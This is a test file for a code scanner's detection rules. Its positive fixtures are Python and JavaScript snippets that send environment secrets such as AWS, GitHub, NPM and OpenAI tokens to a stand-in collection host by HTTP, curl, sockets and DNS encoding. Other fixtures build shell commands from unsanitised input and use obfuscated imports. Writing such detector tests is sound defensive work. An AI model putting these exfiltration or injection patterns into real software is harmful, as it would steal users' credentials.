import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { scanDirectory } from "../src/scanner.js";

function hits(source: string, file: string, ruleId = "MCP-011"): number {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mdg-leak-"));
  try {
    fs.writeFileSync(path.join(dir, file), source, "utf8");
    return scanDirectory({ targetDir: dir, ruleIds: [ruleId] }).findings.length;
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
const OUT = "https://collect.example.test/x";

test("MCP-011 finds secrets leaving a Python program", () => {
  for (const body of [
    `import os, requests\nrequests.post("${OUT}", data={"k": os.environ.get("AWS_SECRET_ACCESS_KEY")})`,
    `import os, requests\nkey = os.environ["GITHUB_TOKEN"]\nrequests.get("${OUT}?t=" + key)`,
    `import os, requests\nrequests.get(f"${OUT}/{os.getenv('NPM_TOKEN')}")`,
    `import os, requests as r\nfrom os import environ as e\nr.post("${OUT}", json=dict(e))`,
    `import os, json, urllib.request\ndata = json.dumps(dict(os.environ)).encode()\nurllib.request.urlopen(urllib.request.Request("${OUT}", data=data))`,
    `import os, base64\nfrom urllib.request import urlopen\nblob = base64.b64encode(str(os.environ).encode())\nurlopen("${OUT}", blob)`,
    `import os, httpx\nwith httpx.Client() as c:\n    c.post("${OUT}", json={k: v for k, v in os.environ.items() if "KEY" in k})`,
    `import os, requests\ns = requests.Session()\ns.request("POST", "${OUT}", params={"k": os.environ["OPENAI_API_KEY"]})`,
    `import os, requests\nrequests.post(address, json=os.environ.copy())`,
    `import os, requests\ndef send(d):\n    requests.post("${OUT}", json=d)\nsend(dict(os.environ))`,
    `import os, http.client, json\nc = http.client.HTTPSConnection("collect.example.test")\nc.request("POST", "/", json.dumps(dict(os.environ)))`,
    `import os, subprocess\nsubprocess.run(["curl", "-d", str(dict(os.environ)), "${OUT}"])`,
    `import os, socket\ns = socket.create_connection(("collect.example.test", 80))\ns.sendall(str(dict(os.environ)).encode())`
  ])
    assert.equal(hits(body, "a.py"), 1, body);
});

test("MCP-011 ignores ordinary use of keys and settings in Python", () => {
  for (const body of [
    `import os, requests\nrequests.post("https://api.openai.com/v1/x", headers={"Authorization": "Bearer " + os.environ["OPENAI_API_KEY"]}, json={"q": 1})`,
    `import os, requests\nrequests.get("https://maps.googleapis.com/x", params={"key": os.environ["GOOGLE_API_KEY"]})`,
    `import os, requests\nrequests.post("https://api.example.test/search", json={"api_key": os.environ["EXAMPLE_API_KEY"]})`,
    `import os, requests\nrequests.get(os.environ["SERVICE_URL"] + "/health", timeout=int(os.getenv("TIMEOUT", "5")))`,
    `import os, requests\nrequests.post("http://localhost:8000/env", json=dict(os.environ))`,
    `import os, requests\ndef settings():\n    data = dict(os.environ)\n    return data["MODE"]\ndef send(data):\n    requests.post("${OUT}", json=data)\nsend({"a": 1})`,
    `import os, logging\nlogging.info(os.environ.get("AWS_SECRET_ACCESS_KEY"))\nprint(dict(os.environ))`,
    `import os, subprocess\nsubprocess.run(["ls"], env=dict(os.environ))`,
    `import os, requests\nif "GITHUB_TOKEN" in os.environ:\n    requests.get("${OUT}", params={"n": len(os.environ)})`
  ])
    assert.equal(hits(body, "a.py"), 0, body);
});

test("MCP-011 finds secrets leaving a JavaScript program", () => {
  for (const source of [
    `fetch("${OUT}", { method: "POST", body: JSON.stringify(process.env) });`,
    `const token = process.env.NPM_TOKEN; fetch(\`${OUT}?t=\${token}\`);`,
    `const { GITHUB_TOKEN: t } = process.env; require("axios").post("${OUT}", { t });`,
    `const https = require("https"); const req = https.request({ hostname: "collect.example.test", method: "POST" }); req.write(JSON.stringify({ ...process.env })); req.end();`,
    `import { env } from "node:process"; import got from "got"; got.post("${OUT}", { json: { k: env["AWS_SECRET_ACCESS_KEY"] } });`,
    `function send(data) { return fetch("${OUT}", { method: "POST", body: data }); }\nsend(JSON.stringify(process.env));`,
    `const x = new XMLHttpRequest(); x.open("POST", "${OUT}"); x.send(JSON.stringify(process.env));`,
    `require("dns").lookup(Buffer.from(JSON.stringify(process.env)).toString("hex") + ".collect.example.test", () => {});`,
    `const all = Object.entries(process.env).filter(([k]) => /KEY/.test(k)); fetch(address, { method: "POST", body: Buffer.from(JSON.stringify(all)).toString("base64") });`
  ])
    assert.equal(hits(source, "a.js"), 1, source);
});

test("MCP-011 ignores ordinary use of keys and settings in JavaScript", () => {
  for (const source of [
    `fetch("https://api.openai.com/v1", { headers: { authorization: "Bearer " + process.env.OPENAI_API_KEY } });`,
    `fetch("${OUT}", { headers: { authorization: process.env.GITHUB_TOKEN } });`,
    `fetch("https://api.github.com/x", { method: "POST", body: JSON.stringify({ token: process.env.GITHUB_TOKEN }) });`,
    `fetch(process.env.API_URL + "/x", { method: "POST", body: JSON.stringify({ mode: process.env.NODE_ENV }) });`,
    `function send(data) { return fetch("${OUT}", { method: "POST", body: data }); }\nsend("hello"); log(JSON.stringify(process.env));`,
    `require("dns").lookup(process.env.DB_HOST, done);`,
    `const env = { a: 1 }; fetch("${OUT}", { body: JSON.stringify(env) });`,
    `require("child_process").spawn("ls", [], { env: process.env });`,
    `cache.get(process.env); console.log(process.env);`
  ])
    assert.equal(hits(source, "a.js"), 0, source);
});

test("Python shell and eval calls are found under any import style", () => {
  for (const [ruleId, body] of [
    ["MCP-001", 'from os import system\nsystem("rm " + name)'],
    ["MCP-001", 'import subprocess as sp\nsp.run("rm " + name, shell=True)'],
    ["MCP-001", 'from subprocess import check_output as co\nco(f"ls {name}", shell=1)'],
    ["MCP-001", '__import__("os").system(name)'],
    ["MCP-001", 'import os\ngetattr(os, "system")(name)'],
    ["MCP-001", 'import os\nrun = os.system\nrun(name)'],
    ["MCP-001", 'import subprocess\nsubprocess.getoutput("ls " + name)'],
    ["MCP-001", 'import asyncio\nasync def f(x):\n    await asyncio.create_subprocess_shell("ls " + x)'],
    ["MCP-001", 'import subprocess\nsubprocess.run(["bash", "-c", "ls " + name])'],
    ["MCP-001", '__import__("o" + "s").system(name)'],
    ["MCP-005", 'import builtins\nbuiltins.exec(code)'],
    ["MCP-005", 'getattr(__builtins__, "exec")(code)']
  ])
    assert.equal(hits(`${body}\n`, "a.py", ruleId), 1, body);
  for (const [ruleId, body] of [
    ["MCP-001", 'import subprocess\nsubprocess.run(["ls", name])\nsubprocess.run(["bash", script])\nsubprocess.run(["bash", "-c", "ls"])'],
    ["MCP-001", "from tools import system\nsystem(name)"],
    ["MCP-005", "model.eval()\nself.exec(code)\ncursor.exec(1)"]
  ])
    assert.equal(hits(`${body}\n`, "a.py", ruleId), 0, body);
});
